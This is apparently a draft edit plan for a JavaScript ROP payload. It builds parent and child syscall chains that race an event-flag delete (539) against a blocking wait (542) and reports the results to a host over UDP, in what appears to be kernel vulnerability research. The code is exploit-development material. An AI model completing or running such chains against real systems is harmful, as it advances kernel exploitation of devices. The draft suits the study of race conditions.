# EVF payload.js edit draft (rebuilt)

**Status: DRAFT ONLY. Not apply-ready. No console was used. Nothing here was
run.**

This is a shorter rebuild of the earlier draft. The local EVF `payload.js` is
not in this repo. This draft uses anchor names for local code. Map each anchor
to the exact name in the local file before use.

See also: [retest plan](wait-delete-retest-plan.md) and
[static model](sys542-wrapper-analysis.md).

## 0. Anchor names

| Draft name | Local meaning |
|---|---|
| `stg` | Existing staging buffer base. |
| `calls` | Existing parent call array. Each record is `{ rax, address, args }`. |
| `poc_syscall(id, args)` | Existing syscall helper. Use the local call-add form. |
| `write32`, `write64` | Existing staging writers. |
| `t` | Existing `native_context.targets` object (`t.load`, `t.store`, `t.store_rax`, `t.pop_rdi`, `t.pop_rax`). |
| `EVF_PIPE_FD` | Local fd of the old handle-patch pipe (the value that was 16 in the old test). |
| `EVF_GATE_RD`, `EVF_GATE_WR` | Local child-gate pipe fds. Use existing names, or add a gate pipe. |
| `EVF_DONE_RD`, `EVF_DONE_WR` | Local child-done pipe fds. Use existing names, or add a done pipe. |
| `childChain` | Pointer from the existing `malloc(0x1100)` for the child chain. |
| `childEmit` | Local child-chain emit helper. Replace with its real name. |
| `argSlot(callIndex, argIndex)` | Existing address of an argument slot in the parent chain. Map to the local helper or field. |
| `emitCopyResult(src, dst)` | Existing result-to-argument copy sequence. It loads a qword from `src` and stores it to `dst` with `t`. |
| `EVF_RES(slot)` | Helper added in Edit 1. It returns the address of a result slot. |

Builder facts (from the earlier repo check):
- `build_call_sequence` writes 18 qwords per parent call: 15 qwords for the
  call and 3 qwords to store RAX into `RESULT_OFF + index * 8`.
- Parent call stride is 144 bytes. The old 22-call chain was 3168 bytes.
- `RESULT_OFF = 0xE000`, `ROP_H = 0x4000`.

Do not add new result slots with hardcoded indices. Inserting calls shifts the
later indices. Use `calls.length` before each added call and store the slot
indices in the record.

## 1. Edit 1 - add the fixed record layout

Add this block before the calls are built and run:

```js
// Record base is stg + EVF_RES_OFF. All fields below are in stg.
var EVF_RES_OFF = 0xE000;              // match builder RESULT_OFF
var EVF_ROP_OFF = 0x4000;              // match builder ROP_H

var EVF_OUT_OFF = 0xE400;              // 8-byte 542 output
var EVF_CHILD_DELETE_RET_OFF = 0xE408; // 8-byte 539 return, written by child
var EVF_CHILD_DONE_OFF = 0xE410;       // 8-byte done marker, written by child
var EVF_WAIT_HANDLE_OFF = 0xE418;      // 8-byte copy of 542 arg0
var EVF_DELETE_HANDLE_OFF = 0xE420;    // 8-byte copy of 539 arg0
var EVF_PIPE_FD_OFF = 0xE428;          // 4-byte local patch pipe fd
var EVF_GATE_RD_OFF = 0xE42C;          // 4-byte gate read fd
var EVF_GATE_WR_OFF = 0xE430;          // 4-byte gate write fd
var EVF_CREATE_SLOT_OFF = 0xE434;      // 4-byte slot index of 538
var EVF_WAIT_SLOT_OFF = 0xE438;        // 4-byte slot index of 542
var EVF_REC_LEN = 0x440;               // record: 0xE000 .. 0xE43F

var EVF_OUT = stg + EVF_OUT_OFF;

function EVF_RES(slot) {
  return stg + EVF_RES_OFF + slot * 8;
}
```

After the parent calls are built, add the prefills and the bounds check:

```js
// Output starts as A5 x 8.
write32(EVF_OUT, 0xA5A5A5A5);
write32(EVF_OUT + 4, 0xA5A5A5A5);

// Child fields start as A5 x 8 so a missing child write is visible.
write32(stg + EVF_CHILD_DELETE_RET_OFF, 0xA5A5A5A5);
write32(stg + EVF_CHILD_DELETE_RET_OFF + 4, 0xA5A5A5A5);
write32(stg + EVF_CHILD_DONE_OFF, 0xA5A5A5A5);
write32(stg + EVF_CHILD_DONE_OFF + 4, 0xA5A5A5A5);

// Result slots must stay below the fixed record fields.
if (calls.length * 8 > (EVF_OUT_OFF - EVF_RES_OFF)) {
  throw new Error('EVF_RESULT_AREA_OVERLAPS_RECORD_FIELDS');
}
```

The record sent to the host starts at `stg + 0xE000` and has length `0x440`.
Host offsets from the record base:

| Field | Offset | Size |
|---|---|---|
| `OUT` | `0x400` | 8 |
| `delete_ret` | `0x408` | 8 |
| `child_done` | `0x410` | 8 |
| `wait_handle_arg` | `0x418` | 8 |
| `delete_handle_arg` | `0x420` | 8 |
| `pipe_fd` | `0x428` | 4 |
| `gate_rd` | `0x42C` | 4 |
| `gate_wr` | `0x430` | 4 |
| `create_slot` | `0x434` | 4 |
| `wait_slot` | `0x438` | 4 |

`evf_create_ret` is at record offset `create_slot * 8`. `wait_ret` is at
record offset `wait_slot * 8`. The parser reads the slot indices from the
record. It must not hardcode `result[3]` or `result[8]`.

## 2. Edit 2 - capture the 538 slot and patch handles

Capture the 538 slot at build time. The local call-add code must put the 538
record at `calls[EVF_CREATE_SLOT]`.

```js
// Capture the index before adding 538.
// Do not hardcode result[3] or result[8].
var EVF_CREATE_SLOT = calls.length;

// Add the 538 call here with the local payload's normal call-add code.

if (calls[EVF_CREATE_SLOT].rax !== 538) {
  throw new Error('EVF_CREATE_SLOT_NOT_538');
}
var EVF_CREATE_SRC = EVF_RES(EVF_CREATE_SLOT); // address of the 538 result
```

Replace every old handle-patch source with `EVF_CREATE_SRC`. Write these four
targets from the same source at runtime, using the local result-to-argument
copy sequence (`emitCopyResult`):

```text
EVF_CREATE_SRC -> parent 542 arg0 slot
EVF_CREATE_SRC -> child 539 arg0 slot (before the parent spawns the child)
EVF_CREATE_SRC -> stg + EVF_WAIT_HANDLE_OFF
EVF_CREATE_SRC -> stg + EVF_DELETE_HANDLE_OFF
```

Rules:
- Do not use `result[3]`, `EVF_PIPE_FD`, a thread id, or a constant as the
  handle.
- Do not use the old child-chain pipe write/read pair that patched 539.
- The parent patches the child 539 arg0 slot before the spawn call.
- Record the slot indices and fds in the record area:

```js
write32(stg + EVF_CREATE_SLOT_OFF, EVF_CREATE_SLOT);
write32(stg + EVF_PIPE_FD_OFF, EVF_PIPE_FD);
write32(stg + EVF_GATE_RD_OFF, EVF_GATE_RD);
write32(stg + EVF_GATE_WR_OFF, EVF_GATE_WR);
```

## 3. Edit 3 - add the 542 wait call with five arguments

Capture the 542 slot before adding the call. The five arguments must be in
this order:

| Order | Value | Notes |
|---|---|---|
| 1 | handle | patched from `EVF_CREATE_SRC` at runtime |
| 2 | `1` | pattern |
| 3 | `0x01` | mode |
| 4 | `EVF_OUT` | pointer to the 8-byte output |
| 5 | `0` | timeout pointer (block forever) |

```js
// Capture the index before adding 542.
var EVF_WAIT_SLOT = calls.length;

// Add the 542 call with the local call-add form. Example only:
// poc_syscall(542, [0, 1, 0x01, EVF_OUT, 0]);
// The arg0 placeholder 0 must be patched from EVF_CREATE_SRC at runtime.

if (calls[EVF_WAIT_SLOT].rax !== 542) {
  throw new Error('EVF_WAIT_SLOT_NOT_542');
}
write32(stg + EVF_WAIT_SLOT_OFF, EVF_WAIT_SLOT);
```

Do not swap arguments 4 and 5. Argument 4 is `EVF_OUT`; argument 5 is `0`.
Do not leave arg0 as `0` or as the pipe fd.

## 4. Edit 4 - keep the 8-byte output buffer

- `EVF_OUT = stg + 0xE400` is 8-byte aligned when `stg` is aligned.
- The `A5`x8 prefill is set in Edit 1.
- Pass `EVF_OUT` as argument 4 of 542.
- Include `OUT` at record offset `0x400` in the final UDP send.
- Expected result: eight zero bytes after the wait is canceled. If the bytes
  are still `A5`, the copyout did not happen.

## 5. Edit 5 - child gate, 200 ms delay, and 539

Map these anchors to the local pipe names. If the local payload has no separate
gate or done pipe, add one for each:

```text
EVF_GATE_RD = local gate pipe read fd
EVF_GATE_WR = local gate pipe write fd
EVF_DONE_RD = local done pipe read fd
EVF_DONE_WR = local done pipe write fd
```

Child chain order (use the local `childEmit` helper name):

```text
1. read(EVF_GATE_RD, scratch, 1)          // block until the parent opens the gate
2. nanosleep(200 ms)
3. 539 with arg0 = patched child handle slot
4. store 539 RAX -> stg + EVF_CHILD_DELETE_RET_OFF
5. store 1       -> stg + EVF_CHILD_DONE_OFF
6. write(EVF_DONE_WR, &one, 1)            // tell the parent the record is ready
```

Parent chain order after the child is spawned:

```text
1. write(EVF_GATE_WR, &one, 1)            // release the child
2. 542(handle, 1, 0x01, EVF_OUT, 0)       // blocks; child deletes after 200 ms
3. read(EVF_DONE_RD, &byte, 1)            // wait for child record fields
4. send UDP record: stg + EVF_RES_OFF, EVF_REC_LEN
```

Also:
- Remove the old 4080-byte child chain fill.
- Keep the new child chain inside `malloc(0x1100)`.
- The parent must not enter 542 before the 538 handle is patched into both
  arg0 slots.
- The parent must send the record only after 542 returns and the child is
  done.

## 6. Edit 6 - final UDP record and host checks

Update the existing final record send to these arguments:

```js
var EVF_UDP_RECORD = stg + EVF_RES_OFF;
var EVF_UDP_LENGTH = EVF_REC_LEN;
```

- If the old payload sends the record more than once, update every copy.
- Keep the final stop or nanosleep after the send.
- The host reads `create_slot` at `0x434` and `wait_slot` at `0x438`.
- The host checks:
  - `evf_create_ret` is a valid handle (> 2, nonzero).
  - `wait_handle_arg === delete_handle_arg === evf_create_ret`.
  - No handle field equals `pipe_fd` (old bug value 16).
  - `wait_ret` low 32 bits equal `0x0000000D`.
  - `OUT` is eight zero bytes, not `A5`x8.
  - `delete_ret === 0`.
  - `child_done === 1`.
  - No crash or 10 s hang.

## 7. Names still needed from the local payload.js

This rebuilt draft cannot replace these names because the local file is not
available:

- Gate pipe, done pipe, and patch pipe fd variables.
- The child-chain emit helper name (shown as `childEmit`).
- The call-add form and the argument-slot address helper.
- The final UDP send call and its record buffer argument.

Map these anchors before use. Run only offline checks after the mapping.
